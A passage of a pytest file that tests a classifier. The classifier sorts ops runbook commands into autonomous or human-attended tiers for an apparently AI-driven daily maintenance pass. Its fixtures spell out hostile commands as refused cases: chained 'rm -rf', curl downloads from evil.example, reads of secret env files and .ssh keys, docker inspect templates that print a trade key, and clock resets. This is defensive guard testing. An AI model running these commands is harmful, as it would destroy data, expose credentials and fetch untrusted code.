"""TDD for `infra/scripts/ops_daily.py`'s tier classifier: its shapes, its escapes, its read-safe roots and its grep
pins, held to the commands `infra/runbooks/engine.md` runs and to the destructive ones `CLAUDE.md` forbids; each is
named here so `infra/scripts/consumers.sh --direct` maps it to this file."""

from __future__ import annotations

import dataclasses
import hashlib
import re
import string

import pytest

from tests.ops_daily_fixtures import _RUNBOOKS, _destructive, _identity, _runbook_commands, ops_daily

# infra/runbooks/observability.md, the alloy-dark section -- one body serving nas, ops AND both
# capture hosts, which is why the host is an argument and not read out of the step.
_ALLOY_RESTART = "Restart it — safe, and the usual fix: `sudo docker restart grafana-alloy`."


@pytest.mark.parametrize(
    "host,expected",
    [
        ("ops", ops_daily.Tier.AUTONOMOUS),
        ("nas", ops_daily.Tier.AUTONOMOUS),
        ("zcrypto", ops_daily.Tier.PREPARED),
        ("zcrypto-red", ops_daily.Tier.PREPARED),
        (None, ops_daily.Tier.PREPARED),
    ],
)
def test_the_same_step_is_routine_on_ops_and_attended_on_the_capture_pair(host, expected):
    """Identical text; only the host differs. A classifier reading the text alone must get one of
    these wrong, and the wrong one restarts Alloy on the capture primary unattended."""
    assert ops_daily.classify_action(_ALLOY_RESTART, host=host, resolve=_identity) is expected


@pytest.mark.parametrize(
    "text",
    [
        'Read the ladder: `sudo docker logs zcrypto-capture 2>&1 | grep -E "checksum desync"`.',
        "`uv run python infra/scripts/grafana-query.py 'zcrypto_capture_book_desynced'`",
        "**Engine-side**: `sudo docker inspect --format '{{.State.Status}} {{.RestartCount}}' zcrypto-engine`",
        "**Prove the prune ring is alive**: `systemctl list-timers 'zcrypto-*'` and `journalctl -u zcrypto-capture-prune -n 3 --no-pager`",
        "Read the engine's gate: `sudo docker exec zcrypto-engine zcrypto engine exec-status`.",
        "`sudo docker logs zcrypto-capture --since 1h 2>&1 | tail -50`",
        "`df -h /` then `sudo du -xsh /var/lib/zcrypto-capture/* | sort -h`",
        "`df --output=target /var/lib/zcrypto-capture | tail -n 1`",
    ],
)
def test_a_read_only_step_is_autonomous_even_naming_a_protected_object(text):
    """A read-only step is AUTONOMOUS even when it names a protected object: a classifier keyed on
    the two commonest read verbs would prepare every other logs, grep and journalctl step."""
    assert ops_daily.classify_action(text, host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


_WINDOW_SECTIONS = [
    ("cache.md", "cache-window-read", "zcrypto-valkey3", 3),
    ("ops-node.md", "ops-name-resolution", "ops", 2),
    ("observability.md", "zcrypto-hcio-watchdog", "ops", 1),
]


def _window_reads(page: str, anchor: str) -> list[str]:
    section = (_RUNBOOKS / page).read_text().split(f'<a name="{anchor}"></a>')[1].split("<a name=")[0]
    reads = re.findall(r"`(sudo (?:journalctl|docker logs) [^`\n]+)`", section)
    return [c.replace("<YYYY-MM-DD HH:MM>", "2026-12-05 15:00").replace("<duration>", "2h") for c in reads]


@pytest.mark.parametrize(("page", "anchor", "_host", "fewest"), _WINDOW_SECTIONS)
def test_a_window_section_yields_its_reads(page, anchor, _host, fewest):
    reads = _window_reads(page, anchor)
    assert len(reads) >= fewest and not [c for c in reads if c.count("<")], reads


@pytest.mark.parametrize(
    ("command", "host"),
    [
        *((c, host) for page, anchor, host, _ in _WINDOW_SECTIONS for c in _window_reads(page, anchor)),
        (
            "sudo journalctl _TRANSPORT=kernel --utc --since '2026-12-05 15:00:30 UTC' --until '2026-12-05 15:30 UTC' --no-pager",
            "zcrypto-valkey3",
        ),
    ],
)
def test_the_window_reads_are_autonomous_on_their_hosts(command, host):
    assert ops_daily.classify_action(f"`{command}`", host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "command",
    [
        # journalctl aborts on a zone after a relative span
        'sudo journalctl --utc --since "-1h UTC" --no-pager',
        'sudo journalctl --utc --since "2026-12-05 15:00 CET" --no-pager',
        'sudo docker logs zcrypto-engine --since "2026-12-05 15:00 UTC"',
        "sudo journalctl --list-boots --vacuum-time=1s",
    ],
)
def test_a_zone_or_a_boot_list_vouches_for_no_other_form(command):
    assert ops_daily.classify_action(f"`{command}`", host="zcrypto-valkey3", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "text",
    [
        "On the named host: `sudo systemctl restart zcrypto-capture`.",
        "Stop the daemon, then read its logs: `sudo systemctl stop zcrypto-capture`.",
        "Restart the engine: `sudo systemctl restart zcrypto-engine`.",
        "Clear the kill file: `sudo rm /var/lib/zcrypto-engine/exec/kill`.",
        "Push the rules: `bash infra/scripts/grafana-push.sh`.",
        "Converge: `infra/ansible/scripts/converge.sh site.yml --limit zcrypto-red`.",
        "**The systemd journal**: `sudo journalctl --vacuum-size=200M`.",
        "`sudo docker exec zcrypto-engine zcrypto engine cycle --at 2026-08-29T12:00:00+00:00 --replace`",
        # ONE span, so the docker-exec payload is what decides: a two-span fixture would fail on the
        # `ssh nas` span instead and pass for the wrong reason.
        "`sudo /usr/local/bin/docker exec zcrypto-archive-pull rm /tmp/gate-cache.json`",
        "`ssh nas`, then `sudo /usr/local/bin/docker exec zcrypto-archive-pull rm /tmp/gate-cache.json`",
        "`sudo docker inspect zcrypto-engine`",
    ],
)
def test_a_mutating_or_unscoped_step_is_prepared_on_any_host(text):
    """The dangerous half, pinned by name. The last case is an UNSCOPED inspect: it prints the
    container's environment, which on the engine host is the live trade key."""
    assert ops_daily.classify_action(text, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_a_bare_command_with_no_backticks_is_judged_as_one_command():
    """The skill passes the command bare, so a text carrying no backtick span is judged as one
    command rather than refused for want of a span."""
    assert (
        ops_daily.classify_action("sudo docker logs zcrypto-capture --since 1h", host="zcrypto", resolve=_identity)
        is ops_daily.Tier.AUTONOMOUS
    )


_OPS_NODE_CENSUSES = (
    "sudo du -xh -d 2 / 2>/dev/null | sort -h | tail -25",
    "sudo du --inodes -x -d 2 /tmp 2>/dev/null | sort -n | tail -20",
)


@pytest.mark.parametrize("cmd", _OPS_NODE_CENSUSES)
def test_ops_node_md_s_own_censuses_are_autonomous_on_ops(cmd):
    # config-selector-ok: exact membership in the page's parsed inline-code spans, not a substring of its text
    assert cmd in set(re.findall(r"`([^`\n]+)`", (_RUNBOOKS / "ops-node.md").read_text()))
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


_PACKAGE_READS = (
    ("hc.md", "zcrypto-hc", "ssh hc dpkg-query -W caddy alloy docker-ce"),
    ("mon.md", "zcrypto-mon", "ssh mon dpkg-query -W grafana loki alloy caddy prometheus"),
    ("zaccess.md", "zcrypto-mon", "ssh mon 'apt-cache policy caddy'"),
)


@pytest.mark.parametrize(("page", "host", "cmd"), _PACKAGE_READS)
def test_a_runbook_s_package_read_is_autonomous_on_the_node_it_names(page, host, cmd):
    # config-selector-ok: exact membership in the page's parsed inline-code spans, not a substring of its text
    assert cmd in set(re.findall(r"`([^`\n]+)`", (_RUNBOOKS / page).read_text()))
    assert ops_daily.classify_action(f"`{cmd}`", host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        "dpkg-query -l caddy",
        "dpkg-query -s caddy",
        "dpkg-query -L caddy",
        "dpkg-query --admindir /tmp -W caddy",
        "dpkg-query --root=/tmp -W caddy",
        "apt-cache gencaches",
        "sudo apt-get install --only-upgrade caddy",
        "sudo dpkg -i /tmp/caddy.deb",
    ],
)
def test_no_package_action_beyond_the_two_reads_is_autonomous(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="zcrypto-hc", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize("cmd", ["sudo du -d 2 --delete /tmp", "sudo du -d x /tmp", "sudo du --inodes=1 /tmp"])
def test_the_du_shape_still_prepares_an_unknown_flag_a_non_integer_depth_or_a_valued_inodes(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        "sudo /tmp/du -xh -d 2 /",
        "sudo /home/zhaow/du -xh -d 2 /",
        "./du -sh /tmp",
        "/du -sh /tmp",
        "sudo infra/scripts/../../tmp/du -sh /tmp",
        "/tmp/sudo du -sh /tmp",
        "uv run python /tmp/grafana-query.py 'up'",
        "python3 /tmp/grafana-query.py 'up'",
        "bash /tmp/ops-postverify.sh",
        "ssh nas /tmp/docker ps",
        "sudo infra/scripts/du -xh -d 2 /",
        "ssh nas infra/scripts/docker ps",
        "docker exec zcrypto-engine infra/scripts/du -sh /tmp",
    ],
)
def test_a_head_under_another_directory_is_not_the_program_it_names(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        "grafana-query.py 'up'",
        "python3 grafana-query.py 'up'",
        "bash ops-postverify.sh",
        "sh ops-postverify.sh",
        "uv run grafana-query.py 'up'",
        "ssh zcrypto sudo python3 continuity.py",
        "/usr/local/bin/grafana-query.py 'up'",
        "/usr/bin/ops-postverify.sh",
        "ssh nas python3 infra/scripts/grafana-query.py 'up'",
        "ssh nas 'uv run python infra/scripts/grafana-query.py up'",
        "docker exec zcrypto-engine python3 infra/scripts/continuity.py",
    ],
)
def test_a_repo_script_runs_only_from_its_repo_path_on_ops(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_a_file_in_infra_scripts_named_like_a_system_command_changes_no_verdict(monkeypatch, tmp_path):
    (tmp_path / "du").write_text("")
    monkeypatch.setattr(ops_daily, "_REPO_SCRIPTS", tmp_path)
    assert ops_daily.classify_action("`du -sh /tmp`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    assert ops_daily.classify_action("`infra/scripts/du -sh /tmp`", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        "/usr/bin/du -sh /tmp",
        "sudo /usr/local/bin/docker logs zcrypto-archive-pull --since 4h",
        "ssh nas /usr/local/bin/docker ps",
        "ssh nas 'sudo /usr/local/bin/docker ps'",
        "uv run python infra/scripts/grafana-query.py 'up'",
        "uv run python infra/scripts/continuity.py",
        "bash infra/scripts/ops-postverify.sh",
    ],
)
def test_a_head_under_a_system_or_repo_script_directory_is_its_bare_name(cmd):
    assert ops_daily.classify_action(f"`{cmd}`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def test_an_unrecognised_action_is_prepared_never_autonomous():
    assert ops_daily.classify_action("Frobnicate the widget.", host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize("verb", ["up -d cache-proxy", "down", "restart", "config"])
def test_a_compose_command_naming_its_file_carries_the_bare_commands_token(verb):
    assert _destructive(f"sudo docker compose -f /opt/zcrypto-engine/compose.yaml {verb}")
    assert not _destructive("sudo docker compose -f /opt/zcrypto-engine/compose.yaml ps")


def test_no_runbook_command_carrying_a_destructive_token_is_ever_autonomous():
    """The guard against the verb nobody imagined: it does not matter WHICH allowlist entry lets a
    runbook command through, only that no command carrying a destructive token does."""
    offenders = [
        c
        for c in _runbook_commands()
        if _destructive(c) and ops_daily.classify_action(f"`{c}`", host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    ]
    assert not offenders, f"destructive commands classified autonomous: {offenders}"


def test_most_read_only_diagnostics_are_autonomous_on_ops():
    """The opposite failure: an allowlist so narrow the pass refuses its own diagnostics has moved
    halt-at-step-1 rather than fixed it. Close a red here by WIDENING the allowlist with
    corpus-justified read heads, never by narrowing the extraction -- that games a safety floor by
    shrinking its denominator."""
    reads = [c for c in _runbook_commands() if not _destructive(c)]
    autonomous = [
        c for c in reads if ops_daily.classify_action(f"`{c}`", host="ops", resolve=_identity) is ops_daily.Tier.AUTONOMOUS
    ]
    assert len(autonomous) / len(reads) >= 0.70, (
        f"only {len(autonomous)}/{len(reads)} read-only diagnostics classify autonomous; "
        f"refused sample: {sorted(c for c in reads if c not in autonomous)[:12]}"
    )


def test_the_stored_account_block_hashes_to_the_digest_its_section_prints():
    page = (_RUNBOOKS / "engine-procedures.md").read_text()
    section = page[page.index('<a name="engine-clear-stored-account"></a>') :]
    block = re.search(r"^```bash\n(.*?)^```$", section, re.S | re.M).group(1)
    # What the block's two `IFS= read -r -d ''` lines hold, and its check line hashes: each heredoc's body, whole.
    texts = [re.search(rf"<<'{tag}'\n(.*?\n){tag}\n", block, re.S).group(1) for tag in ("PY", "SH")]
    printed = re.search(r"sha256sum` prints `([0-9a-f]{64})`", section).group(1)

    assert hashlib.sha256("".join(texts).encode()).hexdigest() == printed, (
        "the block under engine-clear-stored-account no longer hashes to the digest its check line prints -- an "
        "operator's paste check would refuse the page's own block; an edit to the block states its new digest"
    )


def test_the_stored_account_check_line_hashes_both_texts_the_block_reads():
    page = (_RUNBOOKS / "engine-procedures.md").read_text()
    section = page[page.index('<a name="engine-clear-stored-account"></a>') :]
    command = re.search(r"`([^`]*sha256sum)` prints `[0-9a-f]{64}`", section).group(1)

    assert command == """printf '%s' "$ACCT_PY$ACCT_SH" | sha256sum""", (
        f"the check line under engine-clear-stored-account reads {command!r}: the digest beside it is of the Python "
        "text followed by the function's text, each whole, so another command prints another digest over a correct paste"
    )


def test_the_red_button_is_never_autonomous():
    """The unattended daily pass reads these runbooks and classifies every command in them. This
    one closes the whole book at market; nothing may ever run it without a person."""
    for command in ("sudo zcrypto-flatten", "sudo zcrypto-flatten --execute"):
        assert ops_daily.classify_action(f"`{command}`", host="zcrypto", resolve=_identity) is not ops_daily.Tier.AUTONOMOUS


# Every wrapping of the red button an operator or a runbook would really produce, each paired with a
# read command wearing the SAME wrapper: without the read half, a classifier that refuses everything
# -- or a typo in the button's spelling -- passes every row.
_RED_BUTTON_WRAPPINGS = (
    ("sudo zcrypto-flatten", "sudo docker logs zcrypto-engine --since 1h"),
    ("sudo zcrypto-flatten --execute", "sudo docker logs zcrypto-engine --since 1h"),
    ("sudo /usr/local/sbin/zcrypto-flatten --execute", "sudo docker logs zcrypto-engine --since 1h"),
    (
        "sudo docker exec zcrypto-engine zcrypto engine flatten --state-dir /var/lib/zcrypto-engine --execute",
        "sudo docker exec zcrypto-engine zcrypto engine exec-status",
    ),
    ("ssh zcrypto sudo zcrypto-flatten --execute", "ssh zcrypto sudo docker logs zcrypto-engine --since 1h"),
    ("zcrypto engine flatten --state-dir /var/lib/zcrypto-engine", "zcrypto engine exec-status"),
)


@pytest.mark.parametrize(("button", "read"), _RED_BUTTON_WRAPPINGS)
def test_no_wrapping_of_the_red_button_reaches_autonomous(button, read):
    """The button is refused through every wrapper `_RED_BUTTON_WRAPPINGS` spells it with, and the
    read wearing the same wrapper stays AUTONOMOUS."""
    assert ops_daily.classify_action(f"`{button}`", host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED
    assert ops_daily.classify_action(f"`{read}`", host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def test_the_classify_subcommand_is_what_the_skill_calls(capsys):
    """The skill branches on this exit code -- an incantation nobody runs is how a procedure's first
    instruction silently rots."""
    assert ops_daily.main(["classify", "--host", "ops", _ALLOY_RESTART]) == 0
    assert capsys.readouterr().out.strip() == "autonomous"
    assert ops_daily.main(["classify", "--host", "zcrypto", _ALLOY_RESTART]) == 3
    assert capsys.readouterr().out.strip() == "prepared"


def test_classify_without_a_host_prepares():
    """Not knowing where an action lands is not permission to run it."""
    assert ops_daily.main(["classify", _ALLOY_RESTART]) == 3


@pytest.mark.parametrize(
    "cmd",
    [
        "cat /etc/foo ; rm -rf /var/lib/zcrypto-engine/store",
        "docker logs zcrypto-capture; sudo systemctl restart zcrypto-capture",
        "docker logs zcrypto-capture & rm -rf /var/lib/zcrypto-capture",
        "echo $(sudo systemctl restart zcrypto-engine)",
        "echo 1 > /var/lib/zcrypto-engine/exec/armed",
        "echo 1 > /var/lib/zcrypto-engine/exec/kill",
        "curl -X DELETE https://healthchecks.io/api/v3/checks/abc",
        "curl -X POST https://example.invalid/api/annotations -d '{}'",
        "curl https://hc-ping.com/some-uuid",
        "docker inspect --format '{{json .Config}}' zcrypto-engine",
        "docker inspect --format '{{.Config.Env}}' zcrypto-engine",
        "docker inspect zcrypto-engine",
    ],
)
def test_shell_composition_and_write_shaped_reads_are_never_autonomous(cmd):
    """Shell composition and write-shaped reads are PREPARED: a redirect into `exec/armed` arms the
    live venue executor, a GET to a ping URL marks a dead-man alive, and `{{json .Config}}` prints
    the engine's Kraken trade key -- no runbook contains such a command, so they are pinned here by
    construction rather than by the corpus."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


_PING_TAIL = "aB3_-aB3_-aB3_-aB3_-x9/zcrypto-capture"


@pytest.mark.parametrize(
    "url",
    [
        f"https://zcrypto-hc.zhaow.me/ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me:443/ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me:0443/ping/{_PING_TAIL}",
        f"https://user@zcrypto-hc.zhaow.me/ping/{_PING_TAIL}",
        "https://hc-ping.com:443/aB3_-aB3_-aB3_-aB3_-x9",
        # curl removes dot segments before it sends, reading `%2e` as a dot and `a%2f..` as one segment.
        f"https://zcrypto-hc.zhaow.me/./ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me/x/../ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me/x/%2e%2e/ping/a%2f../../{_PING_TAIL}",
        # A trailing-dot FQDN names the same host, and curl decodes a percent-encoded one.
        f"https://zcrypto-hc.zhaow.me./ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me.:443/ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.m%45/ping/{_PING_TAIL}",
        # The app decodes the path curl sent before it routes.
        f"https://zcrypto-hc.zhaow.me/%70ing/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me/%70ing/a%2f../../{_PING_TAIL}",
        # A proxy merges a doubled slash, and one may decode `%2f` before it removes dot segments.
        f"https://zcrypto-hc.zhaow.me//ping/{_PING_TAIL}",
        f"https://zcrypto-hc.zhaow.me/x%2f..%2fping/{_PING_TAIL}",
        # An empty authority: each row carries a step past the floor, which matches `zcrypto-hc.zhaow.me/ping` as a substring.
        f"https:///zcrypto-hc.zhaow.me/./ping/{_PING_TAIL}",
        f"https:///zcrypto-hc.zhaow.me/%70ing/{_PING_TAIL}",
    ],
)
def test_a_ping_url_is_prepared_however_it_is_spelled(url):
    assert ops_daily.classify_action(f"curl -fsS {url}", host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd",
    [
        # Operator SPELLINGS: `shlex(punctuation_chars=True)` emits each run of `();<>|&` as ONE
        # token -- `|&` runs the second command, and all three `&>` forms redirect.
        "echo pwned |& rm -rf /tmp/probe_target",
        "echo x |& rm -rf /var/lib/zcrypto-capture",
        "echo x |& sudo systemctl restart zcrypto-engine",
        "echo pwned >& /tmp/probe_redir_both",
        "echo pwned &> /tmp/probe_amp_redir",
        "echo pwned &>> /tmp/probe_amp_append",
        "cat /etc/hostname ;; rm -rf /tmp/x",
        # Writes through an OPERAND, not a verb -- `sort -o FILE`, and uniq's second positional is
        # its output file -- so no list of flags can catch a filename that is one by position.
        "sort -o /tmp/probe_sort_out /etc/hostname",
        "uniq /etc/hostname /tmp/probe_uniq_out",
        "cat /etc/hostname | tee /tmp/probe_tee",
        # journalctl's maintenance writes, beside the `--vacuum-size` that was an earlier Critical.
        "journalctl --update-catalog",
        "journalctl --sync",
        "journalctl --relinquish-var",
        # `date -s` sets the system clock, and the runbooks sudo.
        "date -s '2020-01-01 00:00:00'",
        "date --set=2020-01-01",
    ],
)
def test_the_round_three_escapes_are_refused(cmd):
    """Each string mutates in real bash and is refused on every host -- kept as fixtures because a
    guard is unproven until the defect it names is seen to trip it."""
    for host in ("zcrypto", "ops", "nas"):
        assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.PREPARED, host


@pytest.mark.parametrize(
    "cmd,host",
    [
        ("sudo /usr/local/bin/docker logs --since 3h zcrypto-archive-pull | tail -50", "nas"),
        ("sudo docker inspect grafana-alloy --format '{{.State.Status}} {{.RestartCount}} {{.State.OOMKilled}}'", "ops"),
        ("sudo docker exec zcrypto-engine zcrypto engine exec-status", "zcrypto"),
        ("uv run python infra/scripts/grafana-query.py 'up{job=\"capture_app\"}'", "ops"),
        ("uv run python infra/scripts/grafana-query.py 'count(up{host=\"zcrypto-mon\"})'", "ops"),
        (
            'uv run python infra/scripts/grafana-query.py --loki \'sum(count_over_time({host="ops", container!="liquidations"}[2h]))\'',
            "ops",
        ),
        (
            "uv run python infra/scripts/grafana-query.py --loki "
            '\'sum by (level) (count_over_time({host="zcrypto-hc", container="hc"} |= "is now running" [1h]))\'',
            "ops",
        ),
        ("sudo docker logs --since 5h zcrypto-engine | grep 'not scored'", "zcrypto"),
    ],
)
def test_the_wrappers_and_quoting_the_runbooks_really_use(cmd, host):
    """The runbooks' own spellings stay AUTONOMOUS: a stage is tokenised quote-aware, since an argument's quotes hold
    spaces, braces and `|`."""
    assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


def test_the_query_tool_takes_no_stack_flag():
    step = "uv run python infra/scripts/grafana-query.py --stack mon 'up'"
    assert ops_daily.classify_action(step, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_a_peeled_docker_exec_payload_is_re_examined_never_trusted():
    """`docker exec` is peeled so its payload can be judged -- the peel must not BE the judgement.

    Same container, same wrapper, opposite verdicts: only the payload separates them."""
    assert (
        ops_daily.classify_action("sudo docker exec zcrypto-engine zcrypto engine exec-status", host="zcrypto", resolve=_identity)
        is ops_daily.Tier.AUTONOMOUS
    )
    assert (
        ops_daily.classify_action("sudo docker exec zcrypto-archive-pull rm -f /tmp/gate-cache.json", host="nas", resolve=_identity)
        is ops_daily.Tier.PREPARED
    )


@pytest.mark.parametrize(
    "cmd",
    [
        "sudo docker logs grafana-alloy --since 1h 2>&1 | grep -iE 'collector|error'",
        "sudo docker logs zcrypto-capture 2>&1 | grep -E 'checksum desync|desync recovery'",
        "sudo docker inspect --format '{{.State.Status}} {{.RestartCount}}' zcrypto-engine",
        "curl -fsS http://127.0.0.1:12345/metrics",
        "curl -fsS -m 20 https://zcrypto-hc.zhaow.me/api/v3/status/",
    ],
)
def test_the_true_positives_still_pass(cmd):
    """The other half of the bargain: a guard that refuses everything is not a guard, it is an
    outage. A quoted pipe is data, not composition."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        # Attached and combined short flags: curl accepts every one of these.
        "curl -XDELETE https://healthchecks.io/api/v3/checks/abc",
        "curl -XPOST https://x/api",
        "curl -d{} https://x/api",
        "curl -T/etc/hosts https://x/up",
        "curl -sO https://x/payload",
        # `-o /dev/null` first, so a scan that stops at the first output flag never sees the -X.
        "curl -fsS -o /dev/null -X DELETE https://healthchecks.io/api/v3/checks/abc",
        # DNS is case-insensitive; the ping check must be too.
        "curl https://HC-PING.com/uuid",
        # An interpreter that can shell out, with no redirect for composition to catch.
        "awk 'BEGIN{system(\"rm -rf /tmp/x\")}'",
        # find's siblings of -exec and -delete.
        r"find /var/log -execdir rm -rf {} \;",
        "find / -fprint /var/lib/foo/marker",
        # A backslash-escaped quote: a naive scanner opens a quote span here, treats the real `;` as
        # data, and the `rm` runs.
        "echo \\' ; rm -rf /var/lib/foo",
        "echo \\' & rm -rf /var/lib/foo",
        # An unbalanced quote: bash refuses it, and so must the classifier rather than parsing on.
        'echo "a ; rm -rf /var/lib/foo',
    ],
)
def test_flag_syntax_interpreters_and_escapes_cannot_launder_a_mutation(cmd):
    """Flag syntax, an interpreter and an escape cannot launder a mutation -- the flag lists are
    ALLOWLISTS per command because a denylist misses the attached form, and the lexer is `shlex`
    because a hand-rolled scanner loses to a backslash."""
    assert ops_daily.classify_action(cmd, host="zcrypto", resolve=_identity) is ops_daily.Tier.PREPARED


@pytest.mark.parametrize(
    "cmd,host",
    [
        ("curl -fsS -m 10 -o /dev/null -w '%{http_code}' https://healthchecks.io/", "ops"),
        ("curl -s http://127.0.0.1:12345/metrics", "ops"),
        (
            "curl -fsS -m 20 --retry 2 --retry-delay 5 -o /dev/null -w '%{http_code}\\n' https://zcrypto-mon.zhaow.me/api/health",
            "ops",
        ),
        ("find /var/lib/zcrypto-capture -name '*.parquet' -mmin -3 -ls", "zcrypto"),
        ("sudo docker exec zcrypto-engine zcrypto engine exec-status", "zcrypto"),
    ],
)
def test_the_real_reads_survive_the_allowlists(cmd, host):
    """The allowlists must still admit the runbooks' own GETs and finds -- a guard that refuses
    everything has moved the outage, not removed it."""
    assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        # `curl -o` WRITES the file it names, on the read path that returns AUTONOMOUS before the
        # protected-object veto runs -- naming the unbackfillable capture dir does not stop it.
        "curl -o /var/lib/zcrypto-capture/x.parquet https://evil.example/p",
        "sudo curl -fsS -o /etc/zcrypto/zcrypto.toml https://evil.example/cfg",
        "curl -O https://evil.example/payload",
        "curl --output /tmp/x https://evil.example/p",
        # A Go template reaches the WHOLE object through a bare root reference, so allowlisting the
        # selectors a format mentions is unsound: `{{.Name}}` is safe and `{{json .}}` beside it
        # marshals ContainerJSON, environment included.
        "docker inspect --format '{{.Name}}{{json .}}' zcrypto-engine",
        'docker inspect --format \'{{.Id}}{{index . "Config" "Env"}}\' zcrypto-engine',
        "docker inspect --format '{{json .}}' zcrypto-engine",
        "docker inspect --format='{{.Name}}{{json .}}' zcrypto-engine",
        "docker inspect -f '{{.Name}}{{json .}}' zcrypto-engine",
        "docker inspect --format '{{range .Config.Env}}{{.}}{{end}}' zcrypto-engine",
        # bash reads a command `logs2` redirecting to a file; a raw replace of the noise token turns
        # it into `docker logs zcrypto-engine` and makes the classifier disagree with the shell.
        "docker logs2>/dev/nullzcrypto-engine",
        # A read that surfaces the trade key is the same defect `docker inspect` is guarded against.
        "cat /opt/zcrypto-capture/logship-secrets.env",
        "sudo cat /etc/zcrypto/secrets.env",
        "grep -r KRAKEN /opt/zcrypto-capture/logship-secrets.env",
        "cat infra/ansible/group_vars/all/vault.yml",
        # A glob and a directory carry no secret-shaped token, so a name-matching veto prints the
        # Loki push password through them while every literal filename above reads clean.
        "sudo cat /opt/zcrypto-capture/*",
        "sudo cat /etc/zcrypto-ops/alloy/*",
        "cat /home/deploy/.ssh/*",
        "grep -rF LOKI /etc/zcrypto-ops/",
        "grep -r . /home/deploy/.ssh/",
        # A first-stage grep naming no file walks the working directory, which over `ssh ops` is the
        # deploy user's home, `.ssh/` included -- a read reaching it through no operand at all.
        "grep -r .",
        "grep -r zcrypto",
        "cat /var/log/../opt/zcrypto-capture/logship-secrets.env",
    ],
)
def test_the_round_four_escapes_are_refused(cmd):
    """Curl's writes, a Go template reaching the whole object, and a secret read through a glob, a
    directory or a bare recursion are PREPARED on every host -- the veto is an allowlist of WHERE a
    command may read, never a denylist of secret-looking names."""
    for host in ("zcrypto", "ops", "nas"):
        assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.PREPARED, host


@pytest.mark.parametrize(
    "cmd,host",
    [
        ("curl -fsS -m 10 -o /dev/null -w '%{http_code}\\n' https://healthchecks.io/", "ops"),
        ("sudo docker inspect grafana-alloy --format '{{json .Mounts}}'", "ops"),
        (
            "sudo docker inspect zcrypto-ops-liquidations --format '{{.State.Status}} {{.RestartCount}} {{json .Config.Entrypoint}}'",
            "ops",
        ),
        (
            "sudo docker inspect grafana-alloy --format 'img={{.Config.Image}} restarts={{.RestartCount}} started={{.State.StartedAt}} oom={{.State.OOMKilled}}'",
            "ops",
        ),
        ("sudo ls -la /opt/zcrypto-capture/logship-secrets.env", "zcrypto"),
        ("sha256sum /etc/zcrypto-capture/alloy/conf/config.alloy", "zcrypto"),
        ("cat /var/lib/zcrypto-node-textfile/*.prom", "ops"),
        ("grep -rE '^Storage=' /etc/systemd/journald.conf /etc/systemd/journald.conf.d/", "ops"),
        ("sudo cat /var/lib/zcrypto-engine/exec/kill", "zcrypto"),
        ("cat /mnt/zhao-crypto/.pull-status", "nas"),
        ("grep -A3 group_add /etc/zcrypto-ops/alloy/compose.yaml", "ops"),
        ("sudo docker inspect zcrypto-capture --format 'cpus={{.HostConfig.NanoCpus}} mem={{.HostConfig.Memory}}'", "zcrypto"),
    ],
)
def test_the_round_four_fixes_kept_their_true_positives(cmd, host):
    """The narrow vetoes keep their true positives: `-o` admits `/dev/null` so the dead-man probe
    still runs, the format check grammars the ACTIONS rather than banning `json`, and the secret veto
    covers only heads that print file CONTENT, so `ls -la` still answers a permission check."""
    assert ops_daily.classify_action(cmd, host=host, resolve=_identity) is ops_daily.Tier.AUTONOMOUS


@pytest.mark.parametrize(
    "cmd",
    [
        "docker restart al*",
        "docker stop *",
        "systemctl restart 'zcrypto-*'",
        "systemctl restart zcrypto-*",
        "systemctl stop 'zcrypto-*.service'",
    ],
)
def test_a_mutating_target_is_never_a_glob(cmd):
    """A glob in a mutating container or unit name turns one authorised restart into a mass one, and
    nothing downstream re-checks what it expanded to."""
    assert ops_daily.classify_action(cmd, host="ops", resolve=_identity) is ops_daily.Tier.PREPARED


def test_the_read_patterns_the_exact_unit_class_must_not_break():
    assert (
